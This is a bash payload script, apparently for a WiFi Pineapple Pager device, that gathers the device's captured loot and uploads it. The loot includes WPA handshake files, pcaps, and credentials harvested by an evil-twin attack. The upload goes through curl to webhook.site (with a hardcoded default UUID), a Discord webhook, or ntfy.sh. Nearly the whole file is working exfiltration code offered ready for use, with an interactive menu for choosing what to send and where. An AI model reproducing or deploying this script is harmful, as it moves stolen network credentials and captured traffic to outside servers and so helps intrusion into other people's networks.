#!/bin/bash
# Title: Webhook Exfil
# Description: Collects all loot from the Pager and sends to webhook
#              Supports webhook.site, Discord, ntfy.sh
#              Interactive configuration with saved settings
# Author: p0lygl07
# Version: 2.0
# Category: Exfil

# ============================================================================
# DEFAULTS
# ============================================================================
DEFAULT_WEBHOOK_UUID="76c5f544-448a-4731-8775-49637b6a996a"
DEFAULT_WEBHOOK_SITE="https://webhook.site/${DEFAULT_WEBHOOK_UUID}"
LOOT_BASE="/root/loot"
CONFIG_FILE="/root/loot/exfil_config.conf"

# Load saved config if exists
WEBHOOK_SITE=""
DISCORD_WEBHOOK=""
NTFY_TOPIC=""

if [ -f "$CONFIG_FILE" ]; then
    source "$CONFIG_FILE" 2>/dev/null
fi

# ============================================================================
# SETUP
# ============================================================================
mkdir -p "$LOOT_BASE"

LED Y SOLID
VIBRATE 200 100 200

LOG "green" "========================================"
LOG "green" "       WEBHOOK EXFIL v2.0"
LOG "green" "      by kuliex270 / p0lygl07"
LOG "green" "========================================"
LOG ""

# ============================================================================
# STEP 1 — Configuration Menu
# ============================================================================
__config_active=true
while [ "$__config_active" = "true" ]; do

    # Build status labels
    __ws_status=$([ -n "$WEBHOOK_SITE" ] && echo "SET" || echo "NOT SET")
    __dc_status=$([ -n "$DISCORD_WEBHOOK" ] && echo "SET" || echo "NOT SET")
    __nt_status=$([ -n "$NTFY_TOPIC" ] && echo "SET" || echo "NOT SET")

    __lbl_ws="Webhook.site [$__ws_status]"
    __lbl_dc="Discord [$__dc_status]"
    __lbl_nt="ntfy.sh [$__nt_status]"

    __cfg_sel=$(LIST_PICKER "Exfil Configuration" \
        "Start Exfil" \
        "$__lbl_ws" \
        "$__lbl_dc" \
        "$__lbl_nt" \
        "Use Defaults" \
        "Clear Config" \
        "Exit" \
        "Start Exfil")

    case "$__cfg_sel" in

        "Start Exfil")
            # Check at least one destination configured
            if [ -z "$WEBHOOK_SITE" ] && [ -z "$DISCORD_WEBHOOK" ] && [ -z "$NTFY_TOPIC" ]; then
                ALERT "No destinations configured!\n\nConfigure at least one:\n- Webhook.site\n- Discord\n- ntfy.sh\n\nOr select 'Use Defaults'"
            else
                __config_active=false
            fi
            ;;

        "$__lbl_ws")
            __ws_sel=$(LIST_PICKER "Webhook.site" \
                "Use Default UUID" \
                "Enter Custom UUID" \
                "Enter Full URL" \
                "Clear" \
                "Back" \
                "Use Default UUID")

            case "$__ws_sel" in
                "Use Default UUID")
                    WEBHOOK_SITE="$DEFAULT_WEBHOOK_SITE"
                    LOG "green" "[+] Webhook.site set to default: $DEFAULT_WEBHOOK_UUID"
                    ;;
                "Enter Custom UUID")
                    LOG "yellow" "[*] Enter your webhook.site UUID"
                    LOG "yellow" "[*] Example: 76c5f544-448a-4731-8775-49637b6a996a"
                    __uuid=$(TEXT_INPUT "Webhook UUID" "$DEFAULT_WEBHOOK_UUID")
                    if [ -n "$__uuid" ] && [ "$__uuid" != "$DUCKYSCRIPT_CANCELLED" ]; then
                        WEBHOOK_SITE="https://webhook.site/${__uuid}"
                        LOG "green" "[+] Webhook.site set: $WEBHOOK_SITE"
                    fi
                    ;;
                "Enter Full URL")
                    LOG "yellow" "[*] Enter full webhook URL"
                    __url=$(TEXT_INPUT "Full URL" "https://webhook.site/")
                    if [ -n "$__url" ] && [ "$__url" != "$DUCKYSCRIPT_CANCELLED" ]; then
                        WEBHOOK_SITE="$__url"
                        LOG "green" "[+] Webhook URL set: $WEBHOOK_SITE"
                    fi
                    ;;
                "Clear")
                    WEBHOOK_SITE=""
                    LOG "yellow" "[!] Webhook.site cleared"
                    ;;
            esac
            ;;

        "$__lbl_dc")
            __dc_sel=$(LIST_PICKER "Discord Webhook" \
                "Enter Discord URL" \
                "Clear" \
                "Back" \
                "Enter Discord URL")

            case "$__dc_sel" in
                "Enter Discord URL")
                    LOG "yellow" "[*] Enter Discord webhook URL"
                    LOG "yellow" "[*] Format: https://discord.com/api/webhooks/..."
                    __dc_url=$(TEXT_INPUT "Discord URL" "https://discord.com/api/webhooks/")
                    if [ -n "$__dc_url" ] && [ "$__dc_url" != "$DUCKYSCRIPT_CANCELLED" ]; then
                        DISCORD_WEBHOOK="$__dc_url"
                        LOG "green" "[+] Discord webhook set"
                    fi
                    ;;
                "Clear")
                    DISCORD_WEBHOOK=""
                    LOG "yellow" "[!] Discord webhook cleared"
                    ;;
            esac
            ;;

        "$__lbl_nt")
            __nt_sel=$(LIST_PICKER "ntfy.sh" \
                "Enter Topic Name" \
                "Clear" \
                "Back" \
                "Enter Topic Name")

            case "$__nt_sel" in
                "Enter Topic Name")
                    LOG "yellow" "[*] Enter ntfy.sh topic name"
                    LOG "yellow" "[*] Example: my-pager-alerts"
                    __topic=$(TEXT_INPUT "ntfy Topic" "pager-loot")
                    if [ -n "$__topic" ] && [ "$__topic" != "$DUCKYSCRIPT_CANCELLED" ]; then
                        NTFY_TOPIC="$__topic"
                        LOG "green" "[+] ntfy.sh topic set: $NTFY_TOPIC"
                    fi
                    ;;
                "Clear")
                    NTFY_TOPIC=""
                    LOG "yellow" "[!] ntfy.sh cleared"
                    ;;
            esac
            ;;

        "Use Defaults")
            WEBHOOK_SITE="$DEFAULT_WEBHOOK_SITE"
            LOG "green" "[+] Default webhook set: $DEFAULT_WEBHOOK_SITE"
            ALERT "Default webhook.site configured:\n\n$DEFAULT_WEBHOOK_UUID\n\nReady to exfil."
            __config_active=false
            ;;

        "Clear Config")
            WEBHOOK_SITE=""
            DISCORD_WEBHOOK=""
            NTFY_TOPIC=""
            rm -f "$CONFIG_FILE"
            LOG "yellow" "[!] All configuration cleared"
            ;;

        "Exit")
            LED FINISH
            exit 0
            ;;

    esac

done

# Save config for next run
cat > "$CONFIG_FILE" << CONF
WEBHOOK_SITE="$WEBHOOK_SITE"
DISCORD_WEBHOOK="$DISCORD_WEBHOOK"
NTFY_TOPIC="$NTFY_TOPIC"
CONF

LOG "green" "[+] Configuration saved"

# ============================================================================
# STEP 2 — Check internet connectivity
# ============================================================================
LOG "yellow" "[*] Checking internet connectivity..."
WIFI_IP=$(ip addr show wlan0cli 2>/dev/null | awk '/inet /{print $2}' | cut -d/ -f1)

if [ -z "$WIFI_IP" ]; then
    LOG "red" "[-] No internet connection on wlan0cli"
    ALERT "No Internet Connection\n\nConnect the Pager to WiFi first\nthen run this payload again."
    LED FINISH
    exit 1
fi

LOG "green" "[+] Internet available: $WIFI_IP"

# ============================================================================
# STEP 3 — Select what to exfil
# ============================================================================
EXFIL_SEL=$(LIST_PICKER "What to Exfil" \
    "All Loot" \
    "Handshakes Only" \
    "Reports Only" \
    "Credentials Only" \
    "All Loot")

case "$EXFIL_SEL" in
    "All Loot")         EXFIL_PATH="$LOOT_BASE" ;;
    "Handshakes Only")  EXFIL_PATH="$LOOT_BASE/handshakes" ;;
    "Reports Only")     EXFIL_PATH="$LOOT_BASE" ;;
    "Credentials Only") EXFIL_PATH="$LOOT_BASE/evil-twin" ;;
esac

# ============================================================================
# STEP 4 — Select destination
# ============================================================================
# Build available destinations list
DEST_OPTIONS=()
[ -n "$WEBHOOK_SITE" ] && DEST_OPTIONS+=("Webhook.site")
[ -n "$DISCORD_WEBHOOK" ] && DEST_OPTIONS+=("Discord")
[ -n "$NTFY_TOPIC" ] && DEST_OPTIONS+=("ntfy.sh")
[ ${#DEST_OPTIONS[@]} -gt 1 ] && DEST_OPTIONS+=("All")
DEST_OPTIONS+=("Back")

DEST_DEFAULT="${DEST_OPTIONS[0]}"

DEST_SEL=$(LIST_PICKER "Send To" "${DEST_OPTIONS[@]}" "$DEST_DEFAULT")

# ============================================================================
# STEP 5 — Build exfil package
# ============================================================================
LOG "yellow" "[*] Building exfil package..."

TIMESTAMP=$(date +"%Y-%m-%d_%H%M%S")
EXFIL_REPORT="/tmp/exfil_${TIMESTAMP}.txt"

{
echo "============================================"
echo "PAGER LOOT EXFIL"
echo "Date   : $(date)"
echo "Device : $(hostname)"
echo "IP     : $WIFI_IP"
echo "============================================"
echo ""

# Collect all text reports
find "$EXFIL_PATH" -name "*.txt" 2>/dev/null | while read f; do
    echo "--- FILE: $f ---"
    cat "$f"
    echo ""
done

# Stats
HANDSHAKE_COUNT=$(find "$LOOT_BASE" -name "*.22000" 2>/dev/null | wc -l)
PCAP_COUNT=$(find "$LOOT_BASE" -name "*.pcap" 2>/dev/null | wc -l)
CRED_COUNT=$(find "$LOOT_BASE" -name "credentials*" 2>/dev/null | xargs wc -l 2>/dev/null | tail -1 | awk '{print $1}')

echo "============================================"
echo "STATISTICS"
echo "Handshake files : $HANDSHAKE_COUNT"
echo "PCAP files      : $PCAP_COUNT"
echo "Credentials     : ${CRED_COUNT:-0}"
echo "============================================"
} > "$EXFIL_REPORT"

REPORT_SIZE=$(wc -c < "$EXFIL_REPORT")
LOG "green" "[+] Package built: ${REPORT_SIZE} bytes"

# ============================================================================
# STEP 6 — Send
# ============================================================================
EXFIL_SUCCESS=0

send_webhook_site() {
    LOG "yellow" "[*] Sending to webhook.site..."
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -X POST \
        -H "Content-Type: text/plain" \
        -d "@$EXFIL_REPORT" \
        "$WEBHOOK_SITE")
    if [ "$HTTP_CODE" = "200" ] || [ "$HTTP_CODE" = "204" ]; then
        LOG "green" "[+] Webhook.site OK (HTTP $HTTP_CODE)"
        EXFIL_SUCCESS=$((EXFIL_SUCCESS + 1))
    else
        LOG "red" "[-] Webhook.site failed (HTTP $HTTP_CODE)"
    fi
}

send_discord() {
    LOG "yellow" "[*] Sending to Discord..."
    SUMMARY="**Pager Loot**\n$(date)\nHandshakes: $HANDSHAKE_COUNT | PCAPs: $PCAP_COUNT | IP: $WIFI_IP"
    curl -s -o /dev/null \
        -H "Content-Type: application/json" \
        -d "{\"content\":\"$SUMMARY\"}" \
        "$DISCORD_WEBHOOK"
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -F "file=@${EXFIL_REPORT};filename=loot_${TIMESTAMP}.txt" \
        -F "payload_json={\"content\":\"Full report attached\"}" \
        "$DISCORD_WEBHOOK")
    if [ "$HTTP_CODE" = "200" ] || [ "$HTTP_CODE" = "204" ]; then
        LOG "green" "[+] Discord OK"
        EXFIL_SUCCESS=$((EXFIL_SUCCESS + 1))
    else
        LOG "red" "[-] Discord failed (HTTP $HTTP_CODE)"
    fi
}

send_ntfy() {
    LOG "yellow" "[*] Sending to ntfy.sh/$NTFY_TOPIC..."
    MSG="Pager Loot: HS=$HANDSHAKE_COUNT PCAP=$PCAP_COUNT IP=$WIFI_IP Date=$(date +%H:%M)"
    HTTP_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -d "$MSG" \
        "https://ntfy.sh/$NTFY_TOPIC")
    if [ "$HTTP_CODE" = "200" ]; then
        LOG "green" "[+] ntfy.sh OK"
        EXFIL_SUCCESS=$((EXFIL_SUCCESS + 1))
    else
        LOG "red" "[-] ntfy.sh failed (HTTP $HTTP_CODE)"
    fi
}

case "$DEST_SEL" in
    "Webhook.site") send_webhook_site ;;
    "Discord")      send_discord ;;
    "ntfy.sh")      send_ntfy ;;
    "All")
        [ -n "$WEBHOOK_SITE" ]    && send_webhook_site
        [ -n "$DISCORD_WEBHOOK" ] && send_discord
        [ -n "$NTFY_TOPIC" ]      && send_ntfy
        ;;
esac

# ============================================================================
# CLEANUP
# ============================================================================
rm -f "$EXFIL_REPORT"

LED FINISH
VIBRATE 300 100 300 100 300
RINGTONE "success"

if [ "$EXFIL_SUCCESS" -gt 0 ]; then
    ALERT "EXFIL COMPLETE\n\nSent to $EXFIL_SUCCESS destination(s)\nHandshakes: $HANDSHAKE_COUNT\nPCAPs: $PCAP_COUNT\n\nConfig saved for next run"
else
    ALERT "EXFIL FAILED\n\nNo destinations succeeded\nCheck config and internet"
fi

exit 0
